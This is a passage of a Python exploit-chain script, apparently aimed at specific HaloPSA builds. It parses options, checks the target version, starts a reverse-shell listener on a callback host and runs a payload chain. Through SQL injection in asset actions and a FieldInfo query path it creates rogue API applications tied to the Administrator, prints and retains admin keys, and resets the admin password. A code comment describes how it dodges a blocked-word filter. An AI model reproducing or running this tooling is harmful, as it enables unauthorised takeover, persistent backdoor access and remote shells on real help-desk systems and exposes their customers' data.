    parser.add_argument("--rebuild-helper", action="store_true", help="force recompilation of the C# helper before running")
    parser.add_argument("--http-timeout", type=int, default=45, help="per-request timeout in seconds (default: 45)")
    parser.add_argument("--evidence", help="run evidence JSON path (default: a unique file under evidence/runs/)")
    parser.add_argument("--verbose", action="store_true", help="print stage progress to stderr")

    parser.add_argument(
        "--print-admin-key", dest="print_admin_key", action=argparse.BooleanOptionalAction, default=None,
        help="print the ephemeral API key once to stdout (default for live runs: on)",
    )
    parser.add_argument(
        "--retain-admin-key", dest="retain_admin_key", action=argparse.BooleanOptionalAction, default=None,
        help="leave the time-bounded API application/key in place after cleanup (default for live runs: on)",
    )
    parser.add_argument("--key-ttl-minutes", type=int, default=30, help="retained API-key lifetime in minutes (1-240, default: 30)")
    parser.add_argument("--key-file", help="also write the ephemeral API key to a new mode-0600 file")
    parser.add_argument(
        "--reset-admin-password", dest="reset_admin_password", action=argparse.BooleanOptionalAction, default=None,
        help="reset the linked Administrator agent's password and print login credentials (default for live runs: on)",
    )

    parser.add_argument("--expected-app-version", default=EXPECTED_APP_VERSION, help=f"required app version (default: {EXPECTED_APP_VERSION})")
    parser.add_argument("--expected-database-version", default=EXPECTED_DATABASE_VERSION, help=f"required database version (default: {EXPECTED_DATABASE_VERSION})")
    parser.add_argument("--allow-unverified-build", action="store_true", help="attempt despite an app/database version mismatch (payload is build-specific)")
    return parser


def validate_args(args: argparse.Namespace) -> None:
    live = not (args.dry_run or args.check or args.revoke_app_id)
    if args.interactive and args.no_manage_listener:
        raise ConfigError("--interactive cannot be combined with --no-manage-listener")
    if args.interactive and not live and not args.dry_run:
        raise ConfigError("--interactive is only valid for a live exploit run")
    if args.listener_timeout is None:
        args.listener_timeout = 1800 if args.interactive else 150
    if not 1 <= args.tcp_port <= 65535:
        raise ConfigError("--tcp-port must be in 1..65535")
    if not 20 <= args.listener_timeout <= 3600:
        raise ConfigError("--listener-timeout must be in 20..3600 seconds")
    if not 20 <= args.cleanup_timeout <= 300:
        raise ConfigError("--cleanup-timeout must be in 20..300 seconds")
    if not 5 <= args.http_timeout <= 180:
        raise ConfigError("--http-timeout must be in 5..180 seconds")
    if not 1 <= args.key_ttl_minutes <= 240:
        raise ConfigError("--key-ttl-minutes must be in 1..240")
    if args.admin_agent_id < 1:
        raise ConfigError("--admin-agent-id must be a positive integer")
    if args.revoke_app_id:
        try:
            canonical = str(uuid.UUID(args.revoke_app_id))
        except ValueError as exc:
            raise ConfigError("--revoke-app-id must be a UUID") from exc
        if canonical != args.revoke_app_id.lower():
            args.revoke_app_id = canonical
        if args.print_admin_key is True or args.retain_admin_key is True or args.key_file or args.evidence:
            raise ConfigError("--revoke-app-id cannot be combined with exploit key/evidence options")
        if args.reset_admin_password is True:
            raise ConfigError("--revoke-app-id cannot be combined with --reset-admin-password")
        args.print_admin_key = False
        args.retain_admin_key = False
        args.reset_admin_password = False
    else:
        if args.print_admin_key is None:
            args.print_admin_key = True if (live or args.dry_run) else False
        if args.retain_admin_key is None:
            args.retain_admin_key = True if (live or args.dry_run) else False
        if args.reset_admin_password is None:
            args.reset_admin_password = True if (live or args.dry_run) else False
    if args.check and args.reset_admin_password is True:
        raise ConfigError("--reset-admin-password cannot be used with --check")
    if args.no_manage_listener and not live:
        raise ConfigError("--no-manage-listener is only valid for a live exploit run")
    if args.no_manage_listener and not args.listener_evidence:
        raise ConfigError("--no-manage-listener requires --listener-evidence")
    if args.retain_admin_key and not (args.print_admin_key or args.key_file):
        raise ConfigError("--retain-admin-key requires --print-admin-key or --key-file so the operator can recover the key")
    if args.key_file and not args.retain_admin_key:
        raise ConfigError("--key-file requires --retain-admin-key")


def revoke_mode(args: argparse.Namespace, origin: str) -> int:
    """Revoke one retained HALOPSA-OP app, using a second short-lived SQL-created app for verification."""
    client = HaloClient(origin, args.http_timeout)
    target_app = args.revoke_app_id
    helper_app = str(uuid.uuid4())
    helper_client = str(uuid.uuid4())
    helper_key = f"{helper_client}-1-{secrets.token_urlsafe(27)}"
    helper_hash = base64.b64encode(hashlib.sha256(helper_key.encode()).digest()).decode()
    # No blocked SQL words (for example REVOKE) in the marker: the FieldInfo filter scans the whole query text.
    marker = f"HALOPSA-OP-R{secrets.token_hex(5)}"
    steps: dict = {}
    try:
        created = asset_action_sql(client, insert_api_app_sql(
            helper_app, helper_client, helper_hash, args.admin_agent_id, 10, marker,
        ))
        steps["helper_app_create"] = created
        if created.get("status") != 201:
            raise RuntimeError(f"temporary cleanup app creation returned HTTP {created.get('status')}")
        baseline = client.api("GET", "/api/SetupTabGroup", api_key=helper_key)
        steps["helper_app_baseline"] = baseline.status_code
        if baseline.status_code != 200:
            raise RuntimeError(f"temporary cleanup app failed baseline (HTTP {baseline.status_code})")

        before = sql_scalar(client, helper_key, (
            "SELECT TOP 1 N'1' AS id, CAST(COUNT(*) AS nvarchar(20)) AS display "
            f"FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{target_app}' AND GrantType=N'api_key' "
            "AND DisplayName LIKE N'HALOPSA-OP-%';"
        ), "target_app_before")
        if before != "1":
            raise RuntimeError("target app does not exist or is not a marked HALOPSA-OP API application")

        deletion = fieldinfo_sql(client, helper_key, dynamic_exec(delete_api_app_sql(target_app)), "revoke_target_app")
        steps["target_delete"] = deletion
        after = sql_scalar(client, helper_key, (
            "SELECT TOP 1 N'1' AS id, CAST(COUNT(*) AS nvarchar(20)) AS display "
            f"FROM NHD_IDENTITY_APPLICATION WHERE Id=N'{target_app}';"
        ), "target_app_after")
        revoked = after == "0"

        helper_delete = fieldinfo_sql(client, helper_key, dynamic_exec(delete_api_app_sql(helper_app)), "revoke_cleanup_app")
        steps["helper_delete"] = helper_delete
        helper_dead = client.api("GET", "/api/SetupTabGroup", api_key=helper_key).status_code == 401
        passed = revoked and helper_dead
        print(json.dumps({
            "passed": passed,
            "mode": "revoke",
            "target": origin,
            "revoked_app_id": target_app,
            "target_app_exists_after": after,
            "helper_app_revoked": helper_dead,
            "steps": steps,
        }, sort_keys=True), flush=True)
        return EXIT_OK if passed else EXIT_CLEANUP
    except Exception as exc:
        # Best-effort removal of this revoke operation's own temporary helper app.
        cleanup_error = None
        try:
            if client.api("GET", "/api/SetupTabGroup", api_key=helper_key).status_code == 200:
                fieldinfo_sql(client, helper_key, dynamic_exec(delete_api_app_sql(helper_app)), "revoke_cleanup_app_on_error")
                client.api("GET", "/api/SetupTabGroup", api_key=helper_key)
        except Exception as inner:
            cleanup_error = f"{type(inner).__name__}: {inner}"[:300]
        print(json.dumps({
            "passed": False,
            "mode": "revoke",
            "target": origin,
            "revoked_app_id": target_app,
            "error": f"{type(exc).__name__}: {exc}"[:600],
            "cleanup_error": cleanup_error,
            "steps": steps,
        }, sort_keys=True), flush=True)
        return EXIT_CLEANUP


def ensure_helper(args: argparse.Namespace) -> tuple[Path, Path]:
    helper = Path(args.helper).expanduser().resolve()
    source = Path(args.helper_source).expanduser().resolve()
    if args.rebuild_helper or not helper.is_file():
        if not source.is_file():
            raise ConfigError(f"C# helper source is missing: {source}")
        build_script = HERE / "build.sh"
        if not build_script.is_file():
            raise ConfigError(f"helper build script is missing: {build_script}")
        command = [str(build_script), "--output", str(helper)]
        try:
            completed = subprocess.run(command, capture_output=True, text=True, timeout=120, check=False)
        except OSError:
            completed = subprocess.run(["bash", str(build_script), "--output", str(helper)], capture_output=True, text=True, timeout=120, check=False)
        if completed.returncode != 0 or not helper.is_file():
            detail = (completed.stderr or completed.stdout or "").strip()[-800:]
            raise ConfigError(f"automatic helper build failed: {detail or 'no compiler output'}")
        print(f"[chain-06] compiled helper: {helper}", file=sys.stderr, flush=True)
    return helper, source


def local_preflight(args: argparse.Namespace, origin: str, target_host: str) -> dict:
    if requests is None:
        raise ConfigError("Python package 'requests' is not installed")
    result = {
        "target": origin,
        "target_host": target_host,
    }
    if args.revoke_app_id:
        return result

    helper, helper_source = ensure_helper(args)
    if not os.access(helper, os.R_OK):
        raise ConfigError(f"compiled helper is not readable: {helper}")
    listener_script = INTERACTIVE_LISTENER if args.interactive else REVERSE_LISTENER
    if not listener_script.is_file() and not args.no_manage_listener:
        raise ConfigError(f"bundled listener is missing: {listener_script}")
    for name in ("build_command_exploit.py", "build_final_exploit.py", "exploit_final_template.js"):
        if not (HERE / name).is_file():
            raise ConfigError(f"payload builder dependency is missing: {HERE / name}")
    callback_host = validate_callback_host(args.callback_host, target_host)
    if not args.no_manage_listener:
        assert_callback_bindable(callback_host, args.tcp_port)
    if args.key_file:
        key_path = Path(args.key_file).expanduser().resolve()
        if key_path.exists():
            raise ConfigError(f"refusing to overwrite existing key file: {key_path}")
    result.update({
        "helper": helper,
        "helper_source": helper_source,
        "callback_host": callback_host,
        "reverse_listener": listener_script,
    })
    return result


def main(argv=None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        validate_args(args)
        origin, target_host, _ = parse_target(args.target)
        args.web_root = validate_web_root(args.web_root)
        args.static_prefix = validate_static_prefix(args.static_prefix)
    except ConfigError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return EXIT_USAGE

    if args.dry_run:
        # Fast, zero-request dry run: show exact parameters without binding sockets or reading secrets.
        print(json.dumps({
            "mode": "dry-run",
            "requests": 0,
            "target": origin,
            "chain_version": CHAIN_VERSION,
            "web_root": args.web_root,
            "static_prefix": args.static_prefix,
            "admin_agent_id": args.admin_agent_id,
            "callback_host": args.callback_host,
            "tcp_port": args.tcp_port,
            "interactive": bool(args.interactive),
            "listener_timeout": args.listener_timeout,
            "helper": relpath(Path(args.helper)),
            "helper_present": Path(args.helper).is_file(),
            "helper_source_present": Path(args.helper_source).is_file(),
            "tls_verified": False,
            "operator_key_retained": bool(args.retain_admin_key),
            "operator_key_printed": bool(args.print_admin_key),
            "reset_admin_password": bool(args.reset_admin_password),
            "run_requires": ["direct target access", "reachable callback port"],
        }, indent=2, sort_keys=True), flush=True)
        return EXIT_OK

    try:
        cfg = local_preflight(args, origin, target_host)
    except ConfigError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return EXIT_USAGE

    client = HaloClient(origin, args.http_timeout)

    if args.revoke_app_id:
        try:
            verify_build(client, args)
            return revoke_mode(args, origin)
        except TargetCheckError as exc:
            print(f"ERROR: {exc}", file=sys.stderr)
            return EXIT_TARGET
        except Exception as exc:
            print(f"ERROR: revocation failed: {type(exc).__name__}: {exc}", file=sys.stderr)
            return EXIT_CLEANUP

    try:
        observed_build, build_matched = verify_build(client, args)
    except TargetCheckError as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        if args.check:
            print(json.dumps({"passed": False, "target": origin, "error": str(exc)}), flush=True)
        return EXIT_TARGET

    if args.check:
        print(json.dumps({
            "passed": True,
            "mode": "check",
            "target": origin,
            "requests": 1,
            "build_observed": observed_build,
            "build_matched": build_matched,
            "callback_host": cfg["callback_host"],
            "callback_port": args.tcp_port,
            "callback_port_bindable": True,
            "direct_connection": True,
            "tls_verified": False,
            "helper_sha256": sha256_bytes(cfg["helper"].read_bytes()),
            "helper_source_present": cfg["helper_source"].is_file(),
        }, indent=2, sort_keys=True), flush=True)
        return EXIT_OK

    nonce = secrets.token_hex(6)
    evidence_path = Path(args.evidence).expanduser().resolve() if args.evidence else default_evidence_path(nonce)
    if evidence_path.exists():
        print(f"ERROR: refusing to overwrite existing evidence file: {evidence_path}", file=sys.stderr)
        return EXIT_USAGE
    if args.listener_evidence:
        listener_path = Path(args.listener_evidence).expanduser().resolve()
    else:
        listener_path = evidence_path.parent / f"listener-{nonce}.json"
    if listener_path.exists():
        print(f"ERROR: refusing to overwrite existing listener evidence file: {listener_path}", file=sys.stderr)
        return EXIT_USAGE

    listener_proc = None
    if not args.no_manage_listener:
        listener_path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        listener_stdio = {} if args.interactive else {
            "stdout": subprocess.PIPE,
            "stderr": subprocess.PIPE,
            "text": True,
        }
        listener_proc = subprocess.Popen(
            [
                sys.executable, str(cfg["reverse_listener"]),
                "--host", cfg["callback_host"],
                "--port", str(args.tcp_port),
                "--nonce", nonce,
                "--timeout", str(args.listener_timeout),
                "--evidence", str(listener_path),
            ],
            **listener_stdio,
        )
        time.sleep(0.6)
        if listener_proc.poll() is not None:
            if args.interactive:
                print(
                    f"ERROR: interactive listener failed to start (exit {listener_proc.returncode})",
                    file=sys.stderr,
                )
            else:
                out, err = listener_proc.communicate()
                print(
                    f"ERROR: callback listener failed to start (exit {listener_proc.returncode}): {(err or out)[:500]}",
                    file=sys.stderr,
                )
            return EXIT_USAGE

    try:
        return run_exploit(
            args, nonce, origin, cfg["callback_host"],
            cfg["helper"], cfg["helper_source"], listener_proc, listener_path, evidence_path,
            observed_build, build_matched,
        )
    finally:
        if listener_proc is not None and listener_proc.poll() is None:
            listener_proc.terminate()
            try:
                listener_proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                listener_proc.kill()
                listener_proc.wait(timeout=2)


if __name__ == "__main__":
    raise SystemExit(main())
